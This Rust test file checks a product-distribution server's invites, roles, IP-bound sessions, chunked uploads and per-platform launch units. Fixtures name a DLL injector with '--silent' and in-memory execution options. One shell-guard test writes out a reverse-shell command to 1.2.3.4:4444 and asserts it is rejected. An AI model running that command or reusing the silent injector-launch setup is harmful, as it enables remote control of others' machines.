mod common;

use common::{default_device, make_invite, new_service, panel_login, temp_store};
use loader_api::Unit;
use serde_json::json;
use simona_server::{
    catalog::{authorize_client_blob, product, raw_text, set_unit, unit_for_platform},
    store::{Account, MAX_BLOB_SIZE},
};
use std::fs;

#[test]
fn allows_binaries_and_rejects_traversal() {
    for bad in ["../a.txt", "/a.md", "a.txt/../b.md", ".hidden"] {
        let (mut s, p) = temp_store();
        assert!(
            product(
                &mut s,
                json!({
                    "product.json": r#"{"id":"guide","role":"act","title":"Guide"}"#,
                    bad: "text"
                })
            )
            .is_err()
        );
        let _ = fs::remove_file(p);
    }

    let (mut store, path) = temp_store();
    let item = product(
        &mut store,
        json!({
            "product.json": r#"{"id":"suite","role":"cue","title":"Suite"}"#,
            "bin/injector.exe": "MZ...",
            "bin/payload.dll": "DLL...",
            "unit.windows.json": r#"{"kind":"exec","entry":"bin/injector.exe","args":["--dll","bin/payload.dll"]}"#
        }),
    )
    .unwrap();
    assert!(item["files"]["bin/injector.exe"]["blob"].is_string());
    assert!(item["files"]["bin/payload.dll"]["blob"].is_string());
    assert_eq!(item["units"]["windows"]["entry"], "bin/injector.exe");
    fs::remove_file(path).unwrap();
}

#[test]
fn encrypted_roles_units_and_chunked_blobs() {
    let (mut app, path) = new_service();
    let invite = make_invite(&mut app, "cue");
    let user = json!({
        "nick": "reader",
        "password": "unique-password",
        "invite": invite,
        "platform": "linux",
        "device": default_device()
    });
    let login = app.call("register", user.clone(), "", "127.0.0.1").unwrap();
    let token = login["token"].as_str().unwrap();
    let panel = panel_login(&mut app);

    let config = app.call("users", json!({}), &panel, "127.0.0.1").unwrap();
    assert_eq!(
        config["roles"],
        json!(loader_api::Role::ALL.map(loader_api::Role::as_str))
    );
    assert_eq!(config["limits"]["file"], loader_api::MAX_BLOB_SIZE);

    // Session bound to peer IP: another IP must be rejected
    assert_eq!(app.call("catalog", json!({}), token, "10.0.0.2"), Err(401));
    assert_eq!(app.call("users", json!({}), &panel, "10.0.0.2"), Err(401));

    assert_eq!(app.call("users", json!({}), token, "127.0.0.1"), Err(403));
    assert_eq!(app.call("catalog", json!({}), &panel, "127.0.0.1"), Err(403));
    let create = json!({"name": "Guide", "files": {}, "dirs": []});
    assert_eq!(
        app.call("save", create.clone(), token, "127.0.0.1"),
        Err(403)
    );
    assert_eq!(
        app.call("workspace", json!({}), token, "127.0.0.1"),
        Err(403)
    );
    for action in [
        "discard", "release", "remove", "publish", "grant", "unit", "logs",
    ] {
        assert_eq!(
            app.call(
                action,
                json!({"name": "Guide", "nick": "reader", "role": "act"}),
                token,
                "127.0.0.1"
            ),
            Err(403)
        );
    }

    let created = app
        .call("save", create.clone(), &panel, "127.0.0.1")
        .unwrap();
    assert_eq!(app.call("save", create, &panel, "127.0.0.1"), Err(409));
    assert_eq!(
        app.call(
            "save",
            json!({"name": "Guide", "revision": created["revision"], "files": {"../bad.txt": "x"}, "dirs": []}),
            &panel,
            "127.0.0.1"
        ),
        Err(400)
    );

    assert_eq!(
        app.call(
            "upload_init",
            json!({"size": MAX_BLOB_SIZE + 1, "text": false}),
            &panel,
            "127.0.0.1"
        ),
        Err(413)
    );
    let binary_payload = [0u8, 159, 146, 150, 0x7f, b'E', b'L', b'F'];
    let init = app
        .call(
            "upload_init",
            json!({"size": binary_payload.len(), "text": false}),
            &panel,
            "127.0.0.1",
        )
        .unwrap();
    let blob_id = init["id"].as_str().unwrap().to_owned();
    app.store
        .upload_chunk(&blob_id, 0, &binary_payload[..4])
        .unwrap();
    app.store
        .upload_chunk(&blob_id, 1, &binary_payload[4..])
        .unwrap();
    let finished = app
        .call("upload_finish", json!({"id": blob_id}), &panel, "127.0.0.1")
        .unwrap();
    assert_eq!(finished["size"], binary_payload.len());
    assert_eq!(finished["text"], false);

    let mut upload = json!({
        "files": {
            "product.json": r#"{"id":"guide","role":"act","title":"Getting started"}"#,
            "app.bin": finished,
            "run.sh": "#!/bin/sh\necho ok\n"
        }
    });
    app.call("publish", upload.clone(), &panel, "127.0.0.1")
        .unwrap();
    assert_eq!(
        app.call("catalog", json!({}), token, "127.0.0.1").unwrap()["items"],
        json!([])
    );

    app.call(
        "grant",
        json!({"nick": "reader", "role": "act"}),
        &panel,
        "127.0.0.1",
    )
    .unwrap();
    let first = app.call("catalog", json!({}), token, "127.0.0.1").unwrap();
    assert_eq!(
        first["items"],
        json!([{"id": "guide", "title": "Getting started", "available": false, "has_scripts": true}])
    );
    assert_eq!(
        app.call("run", json!({"id": "guide"}), token, "127.0.0.1"),
        Err(404)
    );
    assert_eq!(
        authorize_client_blob(&app.store.data, "reader", "linux", "guide", &blob_id),
        Err(404)
    );

    upload["files"]["unit.windows.json"] =
        json!(r#"{"kind":"exec","entry":"app.bin","args":["--fast"]}"#);
    app.call("publish", upload.clone(), &panel, "127.0.0.1")
        .unwrap();
    assert_eq!(
        app.call("run", json!({"id": "guide"}), token, "127.0.0.1"),
        Err(404)
    );

    upload["files"]["unit.linux.json"] =
        json!(r#"{"kind":"shell","entry":"run.sh","command":"sh run.sh","memexec":false}"#);
    app.call("publish", upload.clone(), &panel, "127.0.0.1")
        .unwrap();
    let cards = app.call("catalog", json!({}), token, "127.0.0.1").unwrap();
    assert_eq!(
        cards["items"],
        json!([{"id": "guide", "title": "Getting started", "available": true, "has_scripts": true}])
    );

    let run_manifest = app
        .call("run", json!({"id": "guide"}), token, "127.0.0.1")
        .unwrap();
    assert_eq!(run_manifest["unit"]["entry"], "run.sh");
    assert_eq!(run_manifest["unit"]["kind"], "shell");
    assert_eq!(run_manifest["unit"]["command"], "sh run.sh");
    assert_eq!(run_manifest["unit"]["memexec"], false);
    let scripts = app
        .call("scripts", json!({"id": "guide"}), token, "127.0.0.1")
        .unwrap();
    assert_eq!(scripts["scripts"].as_array().unwrap().len(), 1);
    assert_eq!(scripts["scripts"][0]["path"], "run.sh");
    let url = scripts["scripts"][0]["url"].as_str().unwrap();
    let raw = url.strip_prefix("/raw/guide/").unwrap();
    let (raw_blob, link_token) = raw.split_once("?k=").unwrap();
    assert_eq!(
        raw_text(&app.store, "guide", raw_blob, link_token).unwrap(),
        "#!/bin/sh\necho ok\n"
    );
    assert_eq!(raw_text(&app.store, "guide", raw_blob, "bad"), Err(404));
    assert!(authorize_client_blob(&app.store.data, "reader", "linux", "guide", &blob_id).is_ok());
    assert_eq!(
        app.store.read_chunk_raw(&blob_id, 0).unwrap(),
        &binary_payload[..4]
    );
    assert_eq!(
        app.store.read_chunk_raw(&blob_id, 1).unwrap(),
        &binary_payload[4..]
    );

    app.call(
        "grant",
        json!({"nick": "reader", "role": "cue"}),
        &panel,
        "127.0.0.1",
    )
    .unwrap();
    assert_eq!(
        app.call("catalog", json!({}), token, "127.0.0.1").unwrap()["items"],
        json!([])
    );
    assert_eq!(
        app.call("run", json!({"id": "guide"}), token, "127.0.0.1"),
        Err(404)
    );

    app.call("remove", json!({"id": "guide"}), &panel, "127.0.0.1")
        .unwrap();
    assert_eq!(app.store.blob_meta(&blob_id).err(), Some(404));

    app.call("logout", json!({}), token, "127.0.0.1").unwrap();
    assert_eq!(app.call("catalog", json!({}), token, "127.0.0.1"), Err(401));
    assert!(!fs::read(&path).unwrap().windows(6).any(|s| s == b"reader"));
    assert!(app.call("login", user, "", "127.0.0.1").is_ok());
    fs::remove_file(path).unwrap();
}

#[test]
fn platform_units_and_commands() {
    let (mut store, path) = temp_store();
    let files = json!({
        "product.json": r#"{"id":"guide","role":"cue","title":"Guide"}"#,
        "win/injector.exe": "PE",
        "linux/run.sh": "sh",
        "win/unit.windows.json": r#"{"kind":"exec","entry":"win/injector.exe","args":["--silent"]}"#,
        "linux/unit.linux.json": r#"{"kind":"shell","entry":"linux/run.sh","command":"sh linux/run.sh"}"#
    });
    let item = product(&mut store, files).unwrap();
    assert_eq!(
        unit_for_platform(&item, "windows").unwrap()["entry"],
        "win/injector.exe"
    );
    assert_eq!(
        unit_for_platform(&item, "linux").unwrap()["command"],
        "sh linux/run.sh"
    );

    let updated = set_unit(
        &item,
        "all",
        Unit {
            kind: "open".into(),
            entry: "linux/run.sh".into(),
            args: vec![],
            command: None,
            cleanup: "after_exit".into(),
            memexec: true,
        },
    )
    .unwrap();
    assert_eq!(updated["unit"]["kind"], "open");
    fs::remove_file(path).unwrap();
}

#[test]
fn completed_upload_survives_unrelated_commit() {
    let (mut store, path) = temp_store();
    let upload = store.upload_init(4, false).unwrap();
    let id = upload["id"].as_str().unwrap();
    store.upload_chunk(id, 0, b"data").unwrap();
    store.upload_finish(id).unwrap();
    let mut next = store.data.clone();
    next.users
        .insert("new-user".into(), Account::new("not-a-real-password"));
    store.commit(next).unwrap();
    assert_eq!(store.read_chunk_raw(id, 0).unwrap(), b"data");
    drop(store);
    fs::remove_file(path).unwrap();
}

#[test]
fn product_delivery_mode_and_shell_guard() {
    let (mut app, path) = new_service();
    let panel = panel_login(&mut app);
    let invite = make_invite(&mut app, "cue");
    let tok = app
        .call(
            "register",
            json!({
                "nick": "tester",
                "password": "strong-password-123",
                "invite": invite,
                "platform": "linux",
                "device": default_device()
            }),
            "",
            "127.0.0.1",
        )
        .unwrap()["token"]
        .as_str()
        .unwrap()
        .to_owned();

    // mode = "run": has run.sh, but raw scripts must be hidden
    app.call(
        "publish",
        json!({
            "files": {
                "product.json": r#"{"id":"run-only","title":"Run Only","role":"cue","mode":"run"}"#,
                "run.sh": "#!/bin/sh\necho ok\n",
                "unit.linux.json": r#"{"kind":"exec","entry":"run.sh"}"#
            }
        }),
        &panel,
        "127.0.0.1",
    )
    .unwrap();

    // mode = "links": has unit, but launch must be disabled
    app.call(
        "publish",
        json!({
            "files": {
                "product.json": r#"{"id":"links-only","title":"Links Only","role":"cue","mode":"links"}"#,
                "hub.lua": "print('hi')\n",
                "unit.linux.json": r#"{"kind":"exec","entry":"hub.lua"}"#
            }
        }),
        &panel,
        "127.0.0.1",
    )
    .unwrap();

    // Suspicious reverse shell command must be rejected
    assert_eq!(
        app.call(
            "publish",
            json!({
                "files": {
                    "product.json": r#"{"id":"bad-shell","title":"Bad","role":"cue","mode":"run"}"#,
                    "run.sh": "echo hi\n",
                    "unit.linux.json": r#"{"kind":"shell","entry":"run.sh","command":"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"}"#
                }
            }),
            &panel,
            "127.0.0.1",
        ),
        Err(400)
    );

    let cat = app.call("catalog", json!({}), &tok, "127.0.0.1").unwrap();
    let items = cat["items"].as_array().unwrap();
    let run_item = items.iter().find(|i| i["id"] == "run-only").unwrap();
    assert_eq!(run_item["available"], true);
    assert_eq!(run_item["has_scripts"], false);
    assert_eq!(
        app.call("scripts", json!({"id": "run-only"}), &tok, "127.0.0.1"),
        Err(404)
    );

    let links_item = items.iter().find(|i| i["id"] == "links-only").unwrap();
    assert_eq!(links_item["available"], false);
    assert_eq!(links_item["has_scripts"], true);
    assert_eq!(
        app.call("run", json!({"id": "links-only"}), &tok, "127.0.0.1"),
        Err(404)
    );
    assert!(
        app.call("scripts", json!({"id": "links-only"}), &tok, "127.0.0.1")
            .is_ok()
    );

    drop(app);
    fs::remove_file(path).unwrap();
}
